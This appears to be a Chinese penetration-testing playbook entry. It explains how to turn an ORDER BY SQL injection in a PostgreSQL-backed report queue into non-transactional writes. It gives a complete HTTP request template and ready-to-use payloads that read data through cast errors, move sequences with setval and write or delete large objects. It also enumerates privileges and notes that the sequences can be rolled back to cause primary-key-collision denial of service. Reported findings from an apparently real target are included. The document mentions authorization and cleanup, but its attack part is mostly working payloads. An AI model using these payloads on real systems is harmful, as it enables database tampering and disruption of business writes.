# ORDER BY 注入 → VOLATILE 函数执行 / 非事务性写原语

> 关联：本注入点的基础报错外带链路见 `havanafortuna-bull-downloadreport-orderby-raw-sqli-error-bas`（只读全库）；
> 本文档只讲「从只读再往前一步」：单条 SELECT 表达式里调用 VOLATILE 函数产生的**写副作用**。

## 0. 结论先行

在 `ORDER BY` 注入点（单条 prepared SELECT 的表达式位置）上：

| 想做的事 | 是否可行 | 原因 |
|---|---|---|
| `UPDATE/INSERT/DELETE` 既有业务行 | ❌ | data-modifying CTE 必须位于顶层，报 `WITH clause containing a data-modifying statement must be at the top level` |
| 堆叠多条语句 | ❌ | prepared statement 报 `cannot insert multiple commands into a prepared statement` |
| 调内置 VOLATILE 函数并产生持久副作用 | ✅ | 表达式里可以自由调用函数 |
| `setval()` 改序列 | ✅ 且**非事务性** | 序列写不在事务控制内，语句回滚也不回退 |
| `lo_*` 写 `pg_largeobject` | ✅（有 EXECUTE 即可） | 大对象是库内表数据，但无下游消费者时影响有限 |
| `pg_notify()` | ✅ 执行 | 是否有消费者需另查 |
| 改余额 / approve 提现 / 铸币 | ❌ | 需要真正的 DML 或业务函数，均不可达 |

**定位：有写副作用，但不是任意 DML。** 最大的实际影响是「序列前移/后移」造成的 ID 间隙与主键冲突型业务写入 DoS。

## 1. 前置条件

1. 一个能回显结果的 ORDER BY 注入（报错回显 / 布尔 / 时间均可，本文用报错回显）。
2. 报表查询必须**至少命中一行**——ORDER BY 表达式只在有行时求值；空日期区间会静默成功、什么都不执行。
3. 当前 DB 角色对目标序列有 `UPDATE` 权限，或是序列 owner（`setval` 需要之一）。
4. `lo_*` 需要对应函数 EXECUTE（默认 PUBLIC 可执行，除非被 REVOKE）。
5. 授权边界：先在 lab 或已授权靶标上做，**操作前记录原值**。

## 2. 投递 / 读取模板

以 Bull 队列的报表任务为例（其他 ORDER BY 注入点把 payload 塞进对应参数即可）：

```http
POST /dashboard/api/queues/download-csv-report-queue/add HTTP/1.1
Host: <dashboard-host>
Authorization: Basic <REDACTED>
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Referer: https://<main-host>/

{"name":"DownloadReportJob",
 "data":{"reportName":"getBankingTransaction",
         "filters":{"startDate":"2026-10-01","endDate":"2026-10-08",
                    "orderBy":"<PAYLOAD>"},
         "adminEmail":"a@b.com","adminId":1,"adminUserName":"Tgt"},
 "options":{"attempts":1,"removeOnFail":50}}
```

读取回显：

```http
GET /dashboard/api/queues/download-csv-report-queue/<id>
→ job.failedReason = invalid input syntax for type integer: "<结果>"
   job.finishedOn 非空且 failedReason=null = 表达式成功执行（无回显）
```

要点：
- `removeOnFail` 要够大（如 50），否则失败 job 会被清理读不到。
- 起止日期必须命中真实数据，否则 `success:true` 但没有求值。

统一外壳（要让函数真的执行，同时把结果带出来）：

```sql
-- 回读型：把值塞进 int 转换错误
(select cast((<返回单行 text 的子查询>) as int))

-- 执行型：先执行有副作用的函数，再拼一个必然失败的转换，强制整条语句报错
(select cast(('x'||(select <副作用函数>)::text) as int))

-- void 函数：包一层子查询
(select 1 from (select <void 函数调用>) t)
```

## 3. 可用函数与 payload

### 3.1 setval —— 非事务性序列写（核心）

```sql
-- (a) 基线：读原值，务必记录
orderBy=(select cast((select last_value::text||'|'||is_called::text
                      from public.<seq>) as int))

-- (b) 前移/改值，并强制报错回滚
orderBy=(select cast(('x'||(select setval('public.<seq>'::regclass, 3)::text)) as int))
--   → failedReason: invalid input syntax for type integer: "x3"

-- (c) 回读：仍为 3|true ⇒ 序列写不在事务里，回滚无效
orderBy=(select cast((select last_value::text||'|'||is_called::text
                      from public.<seq>) as int))

-- (d) 还原（第三个参数 false 表示"下一次 nextval 返回该值本身"）
orderBy=(select setval('public.<seq>'::regclass, <原 last_value>, <原 is_called>))
```

为什么这是"写原语"：PostgreSQL 的序列操作用 `nextval/setval` 走独立于 MVCC 的机制，**不参与事务回滚**。因此即使整条 SELECT 因为 cast 失败被撤销，序列值已经落盘。

影响面：
- **前移**：制造 ID 间隙（审计/对账水位异常、按 ID 区间统计失真）。
- **后移到已用区间**：下一次 `INSERT` 取到已存在主键 → 唯一键冲突，该表写入持续失败 = 业务写入 DoS。**生产上不要演示这一步。**
- 不改任何既有行，不能改余额、不能改提现单状态。

权限枚举（一次带出哪些序列可写）：

```sql
(select cast((select string_agg(c.relname||'='||
        has_sequence_privilege(current_user, c.oid, 'UPDATE')::text, ', ')
      from pg_class c join pg_namespace n on n.oid=c.relnamespace
      where c.relkind='S' and n.nspname='public') as int))
```

实测形态：76 个 public 序列 `UPDATE=true`，owner 均 `postgres`，包括提现/用户主键序列。

> 注意：序列权限是 `UPDATE`（还有 `USAGE`/`SELECT`）；只有 `USAGE` 时能 `nextval` 但不能 `setval`。

### 3.2 lo_from_bytea / lo_put / lo_unlink —— 大对象写库

```sql
-- 创建：返回新 oid（传 0 = 新建）
orderBy=(select lo_from_bytea(0, 'probe-data'::bytea))

-- 回读验证（只读）：
orderBy=(select cast((select 'lo='||count(*)||' max='||coalesce(max(loid),0)
                      from pg_largeobject_metadata) as int))
orderBy=(select cast((select convert_from(lo_get(<oid>),'UTF8')) as int))

-- 原地改写：lo_put(oid, offset, bytea)
orderBy=(select 1 from (select lo_put(<oid>, 0, 'MODIFIED'::bytea)) t)

-- 删除
orderBy=(select 1 from (select lo_unlink(<oid>)) t)
```

边界：
- `lo_export` / `lo_import` 常被 REVOKE（`has_function_privilege(...,'EXECUTE')=false`），且无 `pg_write_server_files`/`pg_read_server_files` 角色时**不构成 DB 服务器文件面**。
- 只有当库里存在消费大对象的下游逻辑（报表导出、附件、文档服务）时才有进一步价值；先查 `pg_largeobject_metadata` 里有无业务既有对象、代码里有无 lo_get/lo_export 调用。
- 试验完必须 `lo_unlink` 清理。

### 3.3 pg_notify —— 执行确认

```sql
orderBy=(select 1 from (select pg_notify('', 'x')) t)
-- → failedReason: channel name cannot be empty

orderBy=(select 1 from (select pg_notify('probe_ch', repeat('A',9000))) t)
-- → failedReason: payload string too long
```

两条都是 **PostgreSQL 函数内部的参数校验错误**，证明函数确实被执行。是否有消费者要另查：

```sql
(select cast((select coalesce(string_agg(pid||':'||query,' | '),'none')
              from pg_stat_activity where query ilike '%LISTEN%' and pid<>pg_backend_pid()) as int))
```

无 LISTEN 会话 ⇒ 业务副作用未证实，只能算"能调函数"。

### 3.4 还可以试的只读/低副作用函数（判上限用）

| 目的 | payload 片段 |
|---|---|
| 当前角色 / 是否超级用户 | `current_user`, `(select rolsuper from pg_roles where rolname=current_user)` |
| 角色成员关系 | `pg_has_role('pg_read_server_files','member')::text` |
| 函数权限 | `has_function_privilege('pg_read_file(text)','EXECUTE')::text` |
| advisory lock 占用 | `pg_try_advisory_lock(12345)::text`（会占锁，测试后 `pg_advisory_unlock`） |

## 4. 判据

1. **函数真执行**：拿到来自函数内部的错误（`channel name cannot be empty`、`payload string too long`、`x3` 这类由参数值产生的错误）。
2. **非事务性写成立**：`setval` 后强制整条语句报错，再回读仍是新值。
3. **权限成立**：`has_sequence_privilege(...,'UPDATE')=true`。
4. **大对象写成立**：`lo_from_bytea` 后 `max(loid)` 出现新 oid，`lo_get` 内容匹配。
5. **对照**：`orderBy=1` 与 `(select 1)` 必须成功，`zzz_nonexistent_col` 必须报 `column does not exist`，否则注入点判定不成立。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `success:true` 但无任何回显 | 日期区间无数据，ORDER BY 子查询未求值 → 换有数据的区间 |
| `column "..." does not exist` | payload 被当标识符，说明该处做了引号/白名单 → 注入点不成立 |
| `permission denied for sequence ...` | 当前角色无 UPDATE 也无 owner 权限 → 只能 `nextval` 型影响或放弃 setval |
| `cannot insert multiple commands into a prepared statement` | 堆叠被拒，这是只读边界；改用单条表达式里的函数调用 |
| `WITH clause ... must be at the top level` | data-modifying CTE 不可用；不要继续试 UPDATE 变体 |
| `lo_export` 报 permission denied | 函数 EXECUTE 被 REVOKE，与 lo_put 无关；不代表大对象写不可用 |
| `pg_largeobject` 写入成功但无后续 | 库内无消费者；影响面到此为止，如实记账 |
| 报错回显截断 | 用 `substr(x,1,3000)` / `offset` 分段 |

## 6. 收尾清单（必须做）

1. 序列：`setval(seq, 原 last_value, 原 is_called)`，再回读确认与基线一致。
2. 大对象：`lo_unlink` 所有试验 oid，回读 `count(*)` 与基线一致。
3. advisory lock：`pg_advisory_unlock`。
4. 记录：原值、改动值、还原证据、job id（审计用）。

## 7. 与既有结论的关系

- 只读外带链路与两条投递入口：见 `havanafortuna-bull-downloadreport-orderby-raw-sqli-error-bas`。
- 「ORDER BY 注入做 DML 全被堵」的负向结论仍然成立——本文档不推翻它，只是补充一条**函数副作用**的旁路。
- 库内业务函数（public schema 仅个位数函数、无可写关键表者）的枚举结论见同目标负向条目；那条讲的是"调用业务函数写业务表"，与本文的"内置 VOLATILE 函数副作用"不冲突。
